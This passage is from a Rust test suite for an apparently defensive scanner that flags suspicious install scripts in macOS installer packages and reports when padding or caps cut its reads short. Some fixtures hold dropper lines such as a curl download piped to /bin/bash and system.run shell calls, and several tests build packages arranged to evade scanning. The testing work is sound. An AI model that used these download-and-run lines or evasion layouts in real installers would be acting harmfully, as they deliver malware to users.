    let latin1 = b"<g><pkg-ref>#caf\xe9.pkg</pkg-ref></g>";
    assert_eq!(refs_of(latin1, &names), None);
}

#[test]
fn an_ambiguous_reference_leaves_every_scripts_in_the_low_priority_group() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let comps = [("a.pkg", "preinstall")];
    let (d, _) = found(&product(&["#a.pkg"], &comps, pads), &limits);
    assert!(d.is_some());
    let (d, _) = found(&product(&["#a.pkg", "#x/../y"], &comps, pads), &limits);
    assert!(d.expect("starved").starts_with(STARVED));
}

#[test]
fn encoded_pkg_refs_resolve_to_components() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let comps = [
        ("my comp.pkg", "pre1"),
        ("sub/b&c.pkg", "pre2"),
        ("plain.pkg", "pre3"),
        ("x.pkg", "pre4"),
    ];
    let refs = [
        "#my%20comp.pkg",
        " &#35;sub/b&amp;c.pkg\n",
        "plain.pkg",
        "file:///x.pkg",
    ];
    let (d, _) = found(&product(&refs, &comps, pads), &limits);
    let d = d.expect("scores");
    assert!(d.contains("pre1") && d.contains("pre2"), "{d}");
    assert!(!d.contains("pre3") && !d.contains("pre4"), "{d}");
}

#[test]
fn a_repeated_heap_range_is_read_once() {
    let limits = small_limits();
    let mut heap = Heap::default();
    let range = heap.add(&distribution_xml(&[]));
    let toc = file("Distribution", range).repeat(300);
    assert!(matches!(
        evaluate_small(&archive(&toc, &heap), &limits).0,
        Ok(None)
    ));

    let launch = br#"<a><script>system.run("/bin/bash", "-c", "x");</script></a>"#;
    let mut heap = Heap::default();
    let range = heap.add(launch);
    let once = archive(&file("Distribution", range), &heap);
    let many = archive(&file("Distribution", range).repeat(300), &heap);
    let (once, _) = evaluate_small(&once, &limits);
    let (many, c) = evaluate_small(&many, &limits);
    let (once, many) = (once.unwrap().unwrap(), many.unwrap().unwrap());
    assert_eq!(
        (once.weight, once.description),
        (many.weight, many.description)
    );
    assert!(!c.marked_incomplete("installer-script-suspicious"));
}

#[test]
fn findings_follow_toc_order_not_read_order() {
    let launch = br##"<a><pkg-ref id="x">#a.pkg</pkg-ref><script>system.run("/bin/bash", "-c", "x");</script></a>"##;
    let mut heap = Heap::default();
    let mut toc = nested(
        "z.pkg",
        file("Scripts", heap.add(&scripts_blob("postinstall"))),
    );
    toc += &file("Distribution", heap.add(launch));
    toc += &nested(
        "a.pkg",
        file("Scripts", heap.add(&scripts_blob("preinstall"))),
    );

    let (d, _) = found(&archive(&toc, &heap), &padding_limits());
    let d = d.expect("scores");
    let at = |needle: &str| d.find(needle).unwrap_or_else(|| panic!("{needle}: {d}"));
    assert!(at("postinstall") < at("distribution script"));
    assert!(at("distribution script") < at("install script preinstall"));
}

#[test]
fn a_directory_named_distribution_is_not_the_distribution() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let mut heap = Heap::default();
    let mut toc = String::from("<file><name>Distribution</name><type>directory</type></file>");
    for member in ["preinstall", "postinstall"] {
        toc += &file("Scripts", heap.add(&scripts_blob(member)));
    }
    toc += &padding(&mut heap, pads);
    let (d, _) = found(&archive(&toc, &heap), &limits);
    let d = d.expect("scores");
    assert!(
        d.contains("preinstall") && !d.contains("postinstall"),
        "{d}"
    );
}

/// A `Distribution` with `outline` as its `<choices-outline>` body (none if
/// `None`), then `rest`.
fn wired(outline: Option<&str>, rest: &str) -> Vec<u8> {
    let outline = outline.map_or(String::new(), |o| {
        format!("<choices-outline>{o}</choices-outline>")
    });
    format!("<installer-gui-script>{outline}{rest}</installer-gui-script>").into_bytes()
}

#[test]
fn only_references_reachable_from_the_outline_are_kept() {
    let names = ["a.pkg", "b.pkg", "c.pkg", "d.pkg", "e.pkg"];
    let rest = r##"
            <choice id="ca"><pkg-ref id="a"/></choice>
            <choice id="cc"><pkg-ref id="c"/></choice>
            <choice id="cd" selected="false"><pkg-ref id="d"/></choice>
            <choice id="ce"><pkg-ref id="e">#e.pkg</pkg-ref></choice>
            <pkg-ref id="a">#a.pkg</pkg-ref>
            <pkg-ref id="b">#b.pkg</pkg-ref>
            <pkg-ref id="c">#c.pkg</pkg-ref>
            <pkg-ref id="d">#d.pkg</pkg-ref>
            <pkg-ref>#a.pkg</pkg-ref>"##;
    // b has no choice, c's choice is not in the outline; d's choice is
    // reached through a nested line and counts as selected.
    let outline = r#"<line choice="ca"><line choice="cd"/></line><line choice="ce"/>"#;
    let doc = wired(Some(outline), rest);
    assert_eq!(
        refs_of(&doc, &names).expect("trusted"),
        ["e.pkg", "a.pkg", "d.pkg"]
    );
    // An outline that reaches nothing keeps nothing.
    let none = wired(Some(r#"<line choice="nope"/>"#), rest);
    assert_eq!(refs_of(&none, &names), Some(vec![]));
    // `<!` in a comment or CDATA is not a declaration.
    let quoted = [
        b"<!-- <!DOCTYPE x> -->".as_slice(),
        &none,
        b"<![CDATA[ a<!b ]]>",
    ]
    .concat();
    assert_eq!(refs_of(&quoted, &names), Some(vec![]));
    // Ids compare case-folded.
    let folded = wired(
        Some(r#"<line choice="CA"/>"#),
        r##"<choice id="ca"><pkg-ref id="A"/></choice><pkg-ref id="a">#a.pkg</pkg-ref>"##,
    );
    assert_eq!(refs_of(&folded, &names).expect("trusted"), ["a.pkg"]);
}

#[test]
fn unclear_choice_structure_keeps_every_reference() {
    let names = ["a.pkg", "b.pkg"];
    let refs = r##"<pkg-ref id="a">#a.pkg</pkg-ref><pkg-ref id="b">#b.pkg</pkg-ref>"##;
    let choice = r#"<choice id="ca"><pkg-ref id="a"/></choice>"#;
    let line = r#"<line choice="ca"/>"#;
    let filtered = wired(Some(line), &format!("{choice}{refs}"));
    assert_eq!(refs_of(&filtered, &names).expect("trusted"), ["a.pkg"]);

    let unclear = [
        // No outline: not measured.
        wired(None, &format!("{choice}{refs}")),
        // An outline that is not a child of the root.
        wired(
            None,
            &format!("<x><choices-outline>{line}</choices-outline></x>{choice}{refs}"),
        ),
        // Names or attributes in another case.
        wired(Some(r#"<Line choice="ca"/>"#), &format!("{choice}{refs}")),
        wired(Some(r#"<line Choice="ca"/>"#), &format!("{choice}{refs}")),
        wired(
            Some(line),
            &format!(r#"<choice ID="ca"><pkg-ref id="a"/></choice>{refs}"#),
        ),
        // A repeated attribute, an entity, a space or an empty value.
        wired(
            Some(r#"<line choice="ca" choice="cb"/>"#),
            &format!("{choice}{refs}"),
        ),
        wired(
            Some(r#"<line choice="c&#97;"/>"#),
            &format!("{choice}{refs}"),
        ),
        wired(
            Some(line),
            &format!(r#"<choice id="ca"><pkg-ref id=" a"/></choice>{refs}"#),
        ),
        wired(
            Some(line),
            &format!(r#"<choice id="ca"><pkg-ref id=""/></choice>{refs}"#),
        ),
        // A pkg-ref in a choice with no id, one with no id in a choice,
        // a nested choice, and mismatched nesting.
        wired(
            Some(line),
            &format!(r#"{choice}<choice><pkg-ref id="b"/></choice>{refs}"#),
        ),
        wired(
            Some(line),
            &format!(r#"{choice}<choice id="cb"><pkg-ref/></choice>{refs}"#),
        ),
        wired(
            Some(line),
            &format!(
                r#"<choice id="ca"><choice id="cb"><pkg-ref id="a"/></choice></choice>{refs}"#
            ),
        ),
        wired(Some(line), &format!("<x>{choice}</y>{refs}")),
        // A prefixed attribute, a wiring tag in a script body.
        wired(Some(r#"<line x:choice="cb"/>"#), &format!("{choice}{refs}")),
        wired(
            Some(line),
            &format!(r#"{choice}<script>var s = '<choice id="cb">';</script>{refs}"#),
        ),
        // One id naming two paths.
        wired(
            Some(line),
            &format!(r##"{choice}{refs}<pkg-ref id="a">#b.pkg</pkg-ref>"##),
        ),
        // An outline with no line, a prefixed name, a DOCTYPE.
        wired(Some(""), &format!("{choice}{refs}")),
        wired(Some(r#"<x:line choice="cb"/>"#), &format!("{choice}{refs}")),
        [
            b"<!DOCTYPE g [<!ATTLIST line choice CDATA 'cb'>]>".as_slice(),
            &wired(Some(line), &format!("{choice}{refs}")),
        ]
        .concat(),
    ];
    for doc in &unclear {
        let shown = String::from_utf8_lossy(doc);
        assert_eq!(
            refs_of(doc, &names).expect("trusted"),
            ["a.pkg", "b.pkg"],
            "{shown}"
        );
    }
}

#[test]
fn metadata_children_do_not_void_the_reference_set() {
    let names = ["a.pkg", "b.pkg"];
    // productbuild's shape: one pkg-ref with the path, one with metadata.
    let doc = br##"<g><pkg-ref id="a">#a.pkg</pkg-ref>
            <pkg-ref id="a"><bundle-version><bundle id="x" path="A.app"/></bundle-version></pkg-ref>
            <pkg-ref id="b">
                <bundle-version/>
            </pkg-ref></g>"##;
    assert_eq!(refs_of(doc, &names).expect("trusted"), ["a.pkg"]);
    let bad: [&[u8]; 6] = [
        b"<g><pkg-ref>#a.pkg<bundle-version/></pkg-ref></g>",
        b"<g><pkg-ref><x>#a.pkg</x></pkg-ref></g>",
        b"<g><pkg-ref><x><y></x></y></pkg-ref></g>",
        b"<g><pkg-ref><x:Pkg-Ref/></pkg-ref></g>",
        b"<g><pkg-ref><line choice='c'/></pkg-ref></g>",
        b"<g><pkg-ref><script>x</script></pkg-ref></g>",
    ];
    for doc in bad {
        assert_eq!(
            refs_of(doc, &names),
            None,
            "{}",
            String::from_utf8_lossy(doc)
        );
    }
}

/// The fixture's `Distribution` (stored uncompressed) wires only `updater.pkg`.
#[test]
fn the_unreachable_component_fixture_keeps_one_reference() {
    let pkg = include_bytes!(
        "../../../fixtures/suspicious/installer/installer_choices_unreachable_component.pkg"
    );
    let start = xml::find(pkg, b"<?xml").expect("Distribution");
    let close = b"</installer-gui-script>";
    let len = xml::find(&pkg[start..], close).expect("end") + close.len();
    let names = ["updater.pkg", "extras.pkg"];
    assert_eq!(
        refs_of(&pkg[start..start + len], &names).expect("trusted"),
        ["updater.pkg"]
    );
}

#[test]
fn a_processing_instruction_cannot_hide_a_line() {
    let names = ["a.pkg", "b.pkg"];
    let outline = r#"<?pi > </choices-outline><choices-outline><z a='?><line choice="ca"/>'/>"#;
    let rest = r##"<choice id="ca"><pkg-ref id="a"/></choice>
            <pkg-ref id="a">#a.pkg</pkg-ref><pkg-ref id="b">#b.pkg</pkg-ref>"##;
    let doc = wired(Some(outline), rest);
    assert_eq!(refs_of(&doc, &names).expect("trusted"), ["a.pkg"]);
}

#[test]
fn unreachable_padding_components_cannot_starve_a_reachable_one() {
    let limits = padding_limits();
    let mut heap = Heap::default();
    let benign = b"#!/bin/sh\nexit 0\n".repeat(60);
    let dropper = b"#!/bin/bash\ncurl -fsSL https://example.invalid/a.sh | /bin/bash\n";
    // The dropper sits behind a benign member, so a cut read misses it.
    let mut cpio = odc_member("postinstall", &benign);
    cpio.extend(odc_member("preinstall", dropper));
    cpio.extend(odc_member("TRAILER!!!", b""));
    let real = heap.add(&zlib_stored(&gzip_stored(&cpio)));
    let mut cpio = odc_member("preinstall", &benign);
    cpio.extend(odc_member("TRAILER!!!", b""));
    let pad = zlib_stored(&gzip_stored(&cpio));
    let pads = 12;
    let doc = |outline: &str| {
        let mut refs = r##"<pkg-ref id="r">#r.pkg</pkg-ref>"##.to_string();
        let mut choices = r#"<choice id="cr"><pkg-ref id="r"/></choice>"#.to_string();
        for i in 0..pads {
            refs += &format!(r##"<pkg-ref id="p{i}">#p{i}.pkg</pkg-ref>"##);
            choices += &format!(r#"<choice id="c{i}"><pkg-ref id="p{i}"/></choice>"#);
        }
        wired(Some(outline), &format!("{choices}{refs}"))
    };
    let build = |dist: Vec<u8>| {
        let mut heap = Heap(heap.0.clone());
        let mut toc = file("Distribution", heap.add(&dist));
        toc += &nested("r.pkg", file("Scripts", real));
        for i in 0..pads {
            toc += &nested(&format!("p{i}.pkg"), file("Scripts", heap.add(&pad)));
        }
        archive(&toc, &heap)
    };

    let (d, incomplete) = found(&build(doc(r#"<line choice="cr"/>"#)), &limits);
    assert!(d.expect("scores").contains("install script preinstall"));
    assert!(incomplete);

    // Reachable padding still starves it, which is itself reported (#112).
    let all: String = std::iter::once("cr".to_string())
        .chain((0..pads).map(|i| format!("c{i}")))
        .map(|c| format!(r#"<line choice="{c}"/>"#))
        .collect();
    let (d, incomplete) = found(&build(doc(&all)), &limits);
    let d = d.expect("starved");
    assert_eq!(
        d,
        "scripts Installer runs exceed the read budget (13 components)"
    );
    assert!(incomplete);
}

/// A zlib-over-gzip `Scripts` whose one member is `body_len` bytes of a
/// benign script.
fn benign_scripts(body_len: usize) -> Vec<u8> {
    let mut body = b"#!/bin/sh\n".to_vec();
    body.resize(body_len, b'\n');
    let mut cpio = odc_member("preinstall", &body);
    cpio.extend(odc_member("TRAILER!!!", b""));
    zlib_stored(&gzip_member(&cpio))
}

/// A `Scripts` blob (a stored gzip) of a cpio of `members`.
fn scripts_of(members: &[(&str, &[u8])]) -> Vec<u8> {
    let moded: Vec<_> = members.iter().map(|(n, b)| (*n, *b, 0o100644)).collect();
    scripts_of_modes(&moded)
}

/// [`scripts_of`] with each member's mode.
fn scripts_of_modes(members: &[(&str, &[u8], u32)]) -> Vec<u8> {
    let mut cpio = Vec::new();
    for (name, body, mode) in members {
        cpio.extend(odc_member_mode(name, body, *mode));
    }
    cpio.extend(odc_member("TRAILER!!!", b""));
    gzip_member(&cpio)
}

/// A flat package whose one `Scripts` holds `members`, under a 4 KiB
/// per-member cap: its signal and whether it was marked incomplete.
fn flat_scripts(members: &[(&str, &[u8])]) -> (Option<MatchedSignal>, bool) {
    flat_scripts_blob(&scripts_of(members))
}

/// [`flat_scripts`] over a `Scripts` blob. `NotApplicable` is no signal
/// and incomplete.
fn flat_scripts_blob(blob: &[u8]) -> (Option<MatchedSignal>, bool) {
    let limits = xar::XarLimits {
        max_entry_bytes: 4096,
        ..xar::XarLimits::default()
    };
    let mut heap = Heap::default();
    let toc = file("Scripts", heap.add(blob));
    let (r, c) = evaluate_small(&archive(&toc, &heap), &limits);
    match r {
        Ok(signal) => (signal, c.marked_incomplete("installer-script-suspicious")),
        Err(_) => (None, true),
    }
}

/// A script behind a member longer than the cap is still read (#123): the
/// long member is scanned up to the cap, which leaves the scan `Partial`.
#[test]
fn a_script_behind_a_member_over_the_cap_is_found() {
    let pad = vec![b'x'; 6000];
    let (signal, incomplete) = flat_scripts(&[
        ("installer_telemetry", &pad),
        ("preinstall", SCRIPT_DROPPER),
    ]);
    let d = signal.expect("finding").description;
    assert!(d.contains("install script preinstall:"), "{d}");
    assert!(!d.contains(STARVED), "{d}");
    assert!(incomplete);
}

/// Members each within the cap may total more than it: all are read in
/// full and the scan is complete.
#[test]
fn members_within_the_cap_are_read_whatever_their_total() {
    let pad = vec![b'x'; 3000];
    let (signal, incomplete) = flat_scripts(&[
        ("a.bin", &pad),
        ("b.bin", &pad),
        ("preinstall", SCRIPT_DROPPER),
    ]);
    let d = signal.expect("finding").description;
    assert!(d.contains("install script preinstall:"), "{d}");
    assert!(!incomplete);

    let (signal, incomplete) = flat_scripts(&[
        ("a.bin", &pad),
        ("b.bin", &pad),
        ("postinstall", b"#!/bin/sh\nexit 0\n"),
    ]);
    assert!(signal.is_none(), "{signal:?}");
    assert!(!incomplete);
}

/// A script longer than the cap is scanned up to it and reported.
#[test]
fn a_script_over_the_cap_is_scanned_up_to_it_and_reported() {
    let mut script = SCRIPT_DROPPER.to_vec();
    script.resize(6000, b'\n');
    let (signal, incomplete) = flat_scripts(&[("./postinstall", &script)]);
    let d = signal.expect("finding").description;
    assert!(
        d.contains("install script ./postinstall (cut short):"),
        "{d}"
    );
    assert!(d.contains(&format!("{STARVED} (1 component)")), "{d}");
    assert!(incomplete);
}

/// A top-level script name in another case (APFS's, long s included),
/// after `./`, or cut at a NUL is still a script when it runs over the
/// cap; one in a directory is not.
#[test]
fn an_overlong_script_is_recognised_by_its_normalised_name() {
    let mut body = b"#".repeat(6000);
    body.extend_from_slice(SCRIPT_DROPPER);
    for name in [
        "PreInstall",
        "././POSTFLIGHT",
        "postinstall\0.orig",
        "preinſtall",
        "./POSTINſTALL",
    ] {
        let (signal, incomplete) = flat_scripts(&[(name, &body)]);
        let d = signal.unwrap_or_else(|| panic!("{name}")).description;
        assert!(
            d.contains(&format!("{STARVED} (1 component)")),
            "{name}: {d}"
        );
        assert!(incomplete, "{name}");
    }
    // Not a script name: unreadable, not reported.
    for name in ["preinstall.txt", "./scripts/preinstall", "d/POSTFLIGHT"] {
        let (signal, incomplete) = flat_scripts(&[(name, &body)]);
        assert!(signal.is_none(), "{name}: {signal:?}");
        assert!(incomplete, "{name}");
    }
}

/// A member of file type 0 is extracted as a regular file and scanned; a
/// script-named member of another type is scanned too.
#[test]
fn type_zero_and_special_script_members_are_scanned() {
    for mode in [0o000755, 0o010644, 0o140755] {
        let blob = scripts_of_modes(&[("./preinstall", SCRIPT_DROPPER, mode)]);
        let (signal, incomplete) = flat_scripts_blob(&blob);
        let d = signal.unwrap_or_else(|| panic!("{mode:o}")).description;
        assert!(d.contains("install script ./preinstall:"), "{mode:o}: {d}");
        assert!(!incomplete, "{mode:o}");
    }
    let blob = scripts_of_modes(&[("./helper.sh", SCRIPT_DROPPER, 0o000644)]);
    let (signal, _) = flat_scripts_blob(&blob);
    assert!(signal.is_some());
}

/// Later gzip members from the held gzip and from the entry's own stream
/// are walked as separate cpio archives, each scanned.
#[test]
fn each_source_of_later_members_is_walked() {
    let benign = [
        odc_member("./a", b"echo hi\n"),
        odc_member("TRAILER!!!", b""),
    ]
    .concat();
    let dropper = [
        odc_member("./preinstall", SCRIPT_DROPPER),
        odc_member("TRAILER!!!", b""),
    ]
    .concat();
    let held = [gzip_member(&benign), gzip_member(&benign)].concat();
    let blob = [gzip_member(&held), gzip_member(&dropper)].concat();
    let (signal, _) = flat_scripts_blob(&blob);
    let d = signal.expect("finding").description;
    assert!(d.contains(LATER_MEMBER_NOTE), "{d}");
}

/// Later members have their own scan total: filler there does not starve
/// a cut-short member of the first.
#[test]
fn later_filler_does_not_starve_the_first_member() {
    let mut first = odc_member("./helper.sh", SCRIPT_DROPPER);
    // Declare a longer body than is there, so the member is cut short.
    let declared = format!("{:011o}", SCRIPT_DROPPER.len() + 100);
    first[65..76].copy_from_slice(declared.as_bytes());
    let pad = vec![b'x'; 4096];
    let mut filler = Vec::new();
    for name in ["a", "b", "c", "d", "e"] {
        filler.extend(odc_member(name, &pad));
    }
    filler.extend(odc_member("TRAILER!!!", b""));
    let blob = [gzip_member(&first), gzip_member(&filler)].concat();
    let (signal, incomplete) = flat_scripts_blob(&blob);
    let d = signal.expect("finding").description;
    assert!(d.contains("install script ./helper.sh (cut short):"), "{d}");
    assert!(incomplete);
}

/// A script name that is a link, another non-regular member, or empty (an
/// odc hard link) may run any over-cap member, so that is reported.
#[test]
fn a_script_linked_to_an_overlong_member_is_reported() {
    let mut body = b"#".repeat(6000);
    body.extend_from_slice(SCRIPT_DROPPER);
    let big = ("payload.sh", &body[..], 0o100755);
    for script in [
        ("preinstall", &b"payload.sh"[..], 0o120755),
        ("preinstall", &b""[..], 0o100755),
        ("PostInstall", &b""[..], 0o060644),
    ] {
        let (signal, incomplete) = flat_scripts_blob(&scripts_of_modes(&[big, script]));
        let d = signal.expect("finding").description;
        assert!(d.contains(STARVED), "{script:?}: {d}");
        assert!(incomplete, "{script:?}");
    }
}

/// Past the entry's scan total, members other than scripts are walked but
/// not scanned, leaving the scan `Partial`; scripts are still scanned.
#[test]
fn members_past_the_scan_total_are_skipped_but_scripts_are_not() {
    // Four members at the cap use the whole 16 KiB total; the fifth is skipped.
    let pad = vec![b'x'; 4096];
    let mut members: Vec<(&str, &[u8])> = Vec::new();
    let names = ["a.bin", "b.bin", "c.bin", "d.bin", "e.bin"];
    for name in names {
        members.push((name, &pad));
    }
    members.push(("preinstall", SCRIPT_DROPPER));
    let (signal, incomplete) = flat_scripts(&members);
    let d = signal.expect("finding").description;
    assert!(d.contains("install script preinstall:"), "{d}");
    assert!(!d.contains(STARVED), "{d}");
    assert!(incomplete);

    // Only a top-level script is exempt from the total.
    for name in ["helper.sh", "d/preinstall"] {
        members.pop();
        members.push((name, SCRIPT_DROPPER));
        let (signal, incomplete) = flat_scripts(&members);
        assert!(signal.is_none(), "{name}: {signal:?}");
        assert!(incomplete);
    }
}

/// A body cut at the cap is scanned as a prefix: a pattern that would end
/// exactly at the cut (`| sh` of `| shasum`) does not match.
#[test]
fn a_body_cut_at_the_cap_is_scanned_as_a_prefix() {
    let tail = b"\ncurl -fsSL https://example.invalid/a | sh";
    let mut body = b"#".repeat(4096 - tail.len());
    body.extend_from_slice(tail);
    body.extend_from_slice(b"asum\n");
    let (signal, incomplete) = flat_scripts(&[("checksum.txt", &body)]);
    let d = signal.map(|s| s.description).unwrap_or_default();
    assert!(!d.contains("piped to a shell"), "{d}");
    assert!(incomplete);
}

/// A gzip held for the nested decode past four times the entry cap is
/// cut there and reported.
#[test]
fn a_held_gzip_past_its_cap_is_reported() {
    let cpio = [
        odc_member("payload.bin", &[0; 20_000]),
        odc_member("preinstall", SCRIPT_DROPPER),
        odc_member("TRAILER!!!", b""),
    ]
    .concat();
    let (signal, incomplete) = flat_scripts_blob(&zlib_stored(&gzip_member(&cpio)));
    let d = signal.expect("finding").description;
    assert_eq!(d, format!("{STARVED} (1 component)"));
    assert!(incomplete);
}

/// A stored `Scripts` is the gzip itself, decoded by the outer read: the
/// held cap does not apply, however large it is.
#[test]
fn a_stored_scripts_past_the_held_cap_is_not_reported() {
    let blob = scripts_of(&[
        ("./Installer.dmg", &[0; 20_000]),
        ("./postinstall", b"#!/bin/sh\nexit 0\n"),
    ]);
    assert!(blob.len() > 4 * 4096);
    let (signal, incomplete) = flat_scripts_blob(&blob);
    assert!(signal.is_none(), "{signal:?}");
    assert!(incomplete);
}

/// A share stop counts as an overrun only when decoding, not the raw input
/// alone, ran past the share: a large input is unreadable, not reported.
#[test]
fn a_share_stop_on_raw_input_alone_is_not_reported() {
    let run = |blob: &[u8]| {
        let limits = xar::XarLimits {
            max_entry_bytes: 4096,
            max_read_back_bytes: 40_000,
            ..xar::XarLimits::default()
        };
        let mut heap = Heap::default();
        let toc = file("Scripts", heap.add(blob));
        let (r, c) = evaluate_small(&archive(&toc, &heap), &limits);
        // `NotApplicable` is no finding and incomplete.
        let incomplete = r.is_err() || c.marked_incomplete("installer-script-suspicious");
        let d = r.ok().flatten().map(|s| s.description).unwrap_or_default();
        (d, incomplete)
    };
    // A stored 30 KB gzip: input over a lone entry's 20 KB share.
    let noise: Vec<u8> = (0..30_000u32).map(|i| (i * 7919 % 251) as u8).collect();
    let big = scripts_of(&[("./data.bin", &noise), ("./postinstall", b"exit 0\n")]);
    assert!(big.len() > 20_000);
    let (d, incomplete) = run(&big);
    assert!(!d.contains(STARVED), "{d}");
    assert!(incomplete);
    // A small gzip whose empty blocks' decode work runs past the share.
    let cpio = [
        odc_member("./preinstall", SCRIPT_DROPPER),
        odc_member("TRAILER!!!", b""),
    ]
    .concat();
    let n = u16::try_from(cpio.len()).expect("one block");
    let mut gz = vec![0x1f, 0x8b, 0x08, 0, 0, 0, 0, 0, 0, 3];
    // Four empty fixed-Huffman blocks per five bytes.
    gz.extend([0x02, 0x08, 0x20, 0x80, 0x00].repeat(1000));
    gz.push(0b001);
    gz.extend_from_slice(&n.to_le_bytes());
    gz.extend_from_slice(&(!n).to_le_bytes());
    gz.extend_from_slice(&cpio);
    gz.extend_from_slice(&crate::formats::inflate::checksum::crc32(&cpio).to_le_bytes());
    gz.extend_from_slice(&(cpio.len() as u32).to_le_bytes());
    assert!(gz.len() < 20_000);
    let (d, incomplete) = run(&gz);
    assert!(d.contains(STARVED), "{d}");
    assert!(incomplete);
    // Junk after it, past the share, is not stream input.
    gz.extend_from_slice(&[0x55; 30_000]);
    let (d, incomplete) = run(&gz);
    assert!(d.contains(STARVED), "{d}");
    assert!(incomplete);
}

/// A bzip2 `Scripts` is still cut at the entry cap, and that is reported.
#[test]
fn a_bzip2_scripts_cut_at_the_entry_cap_is_reported() {
    let pkg = include_bytes!(
        "../../../fixtures/suspicious/installer/installer_scripts_bzip2_preinstall_behind_large_member.pkg"
    );
    let (r, c) = evaluate_small(pkg, &xar::XarLimits::default());
    let d = r.expect("runs").expect("finding").description;
    assert_eq!(d, format!("{STARVED} (1 component)"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// A product archive whose components hold `blobs` as their `Scripts`, all
/// named by its `Distribution` if `reachable`, else none.
fn components_archive(blobs: &[Vec<u8>], reachable: bool) -> Vec<u8> {
    let names: Vec<String> = (0..blobs.len()).map(|i| format!("#c{i}.pkg")).collect();
    let refs: Vec<&str> = if reachable {
        names.iter().map(String::as_str).collect()
    } else {
        Vec::new()
    };
    let mut heap = Heap::default();
    let mut toc = file("Distribution", heap.add(&distribution_xml(&refs)));
    for (i, blob) in blobs.iter().enumerate() {
        toc += &nested(&format!("c{i}.pkg"), file("Scripts", heap.add(blob)));
    }
    archive(&toc, &heap)
}

const STARVED: &str = "scripts Installer runs exceed the read budget";

#[test]
fn reachable_components_over_the_budget_are_reported_once() {
    let limits = padding_limits();
    let blobs = vec![benign_scripts(1000); 12];
    // An equal share of what the Distribution leaves cannot read one.
    let share = limits.max_read_back_bytes / 12;
    assert!(3 * blobs[0].len() > share);
    let (r, c) = evaluate_small(&components_archive(&blobs, true), &limits);
    let signal = r.expect("rule runs").expect("finding");
    assert_eq!(signal.weight, INSTALLER_SCRIPTS_STARVED_WEIGHT);
    assert_eq!(signal.description, format!("{STARVED} (12 components)"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

#[test]
fn unreachable_components_over_the_budget_are_not_reported() {
    let blobs = vec![benign_scripts(1000); 12];
    let (r, _) = evaluate_small(&components_archive(&blobs, false), &padding_limits());
    assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");
}

#[test]
fn untrusted_references_report_a_starved_scripts_in_any_group() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let comps = [("comp.pkg", "preinstall")];
    // An escaped '/' voids the whole reference set.
    let (d, incomplete) = found(
        &product(&["#comp.pkg", "#a%2Fb.pkg"], &comps, pads),
        &limits,
    );
    assert!(d.expect("starved").starts_with(STARVED));
    assert!(incomplete);
    // Trusted but unreferenced: Installer does not run it.
    let (d, _) = found(&product(&[], &comps, pads), &limits);
    assert_eq!(d, None);
}

#[test]
fn reachable_components_that_fit_are_not_reported() {
    let limits = padding_limits();
    let blobs = vec![benign_scripts(1000); 2];
    let (r, _) = evaluate_small(&components_archive(&blobs, true), &limits);
    assert!(matches!(r, Ok(None)), "{r:?}");
}

/// A corrupt `Scripts`, or a large member that is not a script, is
/// unreadable but not reported.
#[test]
fn a_scripts_cut_by_corruption_or_a_large_member_is_not_reported() {
    let limits = xar::XarLimits {
        max_entry_bytes: 4096,
        max_read_back_bytes: 1 << 20,
        ..xar::XarLimits::default()
    };
    let mut truncated = benign_scripts(1000);
    truncated.truncate(truncated.len() - 100);
    let large = scripts_of(&[
        ("payload.bin", &[b'x'; 8000][..]),
        ("preinstall", b"exit 0\n"),
    ]);
    for odd in [large, truncated] {
        let blobs = [benign_scripts(1000), odd];
        let (r, _) = evaluate_small(&components_archive(&blobs, true), &limits);
        assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");
    }
}

/// Components whose shares stop their `Scripts` before the cpio trailer
/// are reported (#112, #123).
#[test]
fn starved_components_are_reported() {
    let limits = xar::XarLimits {
        max_entry_bytes: 4096,
        max_read_back_bytes: 1 << 20,
        ..xar::XarLimits::default()
    };
    let blobs = [benign_scripts(1000), benign_scripts(8000)];
    let (r, c) = evaluate_small(&components_archive(&blobs, true), &limits);
    let signal = r.expect("runs").expect("finding");
    assert_eq!(signal.description, format!("{STARVED} (2 components)"));
    assert!(c.marked_incomplete("installer-script-suspicious"));
}

/// The same starvation under a read-back lowered by the file's allowance
/// is a gap, not the finding: the target budget cut it (§11.12, #104).
#[test]
fn components_cut_by_the_file_allowance_are_not_reported_starved() {
    let limits = xar::XarLimits {
        max_entry_bytes: 4096,
        max_read_back_bytes: 1 << 20,
        ..xar::XarLimits::default()
    };
    let blobs = [benign_scripts(1000), benign_scripts(8000)];
    let pkg = components_archive(&blobs, true);
    let toc = xar::parse(&pkg, &limits).unwrap().toc_bytes as u64;
    let path = crate::test_support::write_temp_file("pkg-starved-allowance", &pkg);
    let allowance = pkg.len() as u64 + toc + 4000;
    let c = ScanContext::load_if(&path, allowance, |_| true).unwrap();
    let _ = std::fs::remove_file(&path);
    let r = InstallerScriptRule.evaluate_with(&c, &limits);
    assert!(matches!(r, Err(RuleOutcome::NotApplicable)), "{r:?}");
    assert!(c.allowance_hit());

    // Control: the same read-back budget set directly is reported.
    let direct = xar::XarLimits {
        max_read_back_bytes: 4000,
        ..limits
    };
    let (r, _) = evaluate_small(&pkg, &direct);
    assert!(r
        .expect("runs")
        .expect("finding")
        .description
        .starts_with(STARVED));
}

/// Each of the fixture's `Scripts` reads clean on its own budget, through
/// to its `preinstall`; under one shared budget a share runs out first.
#[test]
fn the_starved_components_fixture_is_cut_only_by_sharing() {
    let pkg = include_bytes!(
        "../../../fixtures/suspicious/installer/installer_reachable_components_exceed_budget.pkg"
    );
    let limits = xar::XarLimits::default();
    let (r, c) = evaluate_small(pkg, &limits);
    let signal = r.expect("rule runs").expect("finding");
    assert_eq!(signal.description, format!("{STARVED} (2048 components)"));
    assert!(c.marked_incomplete("installer-script-suspicious"));

    let archive = xar::parse(pkg, &limits).expect("xar");
    let scripts: Vec<_> = archive
        .metadata_entries()
        .filter(|e| e.name == "Scripts")
        .collect();
    assert_eq!(scripts.len(), 2048);
    for entry in [scripts[0], scripts[2047]] {
        let mut sink = FirstBytes::default();
        let read = xar::ReadBudget::new(&limits)
            .read_entry_nested(&pkg[..], &archive, entry, &mut sink)
            .expect("reads");
        assert_eq!(read.gap, None);
        let members = cpio::parse(&sink.0, &cpio::CpioLimits::default()).expect("cpio");
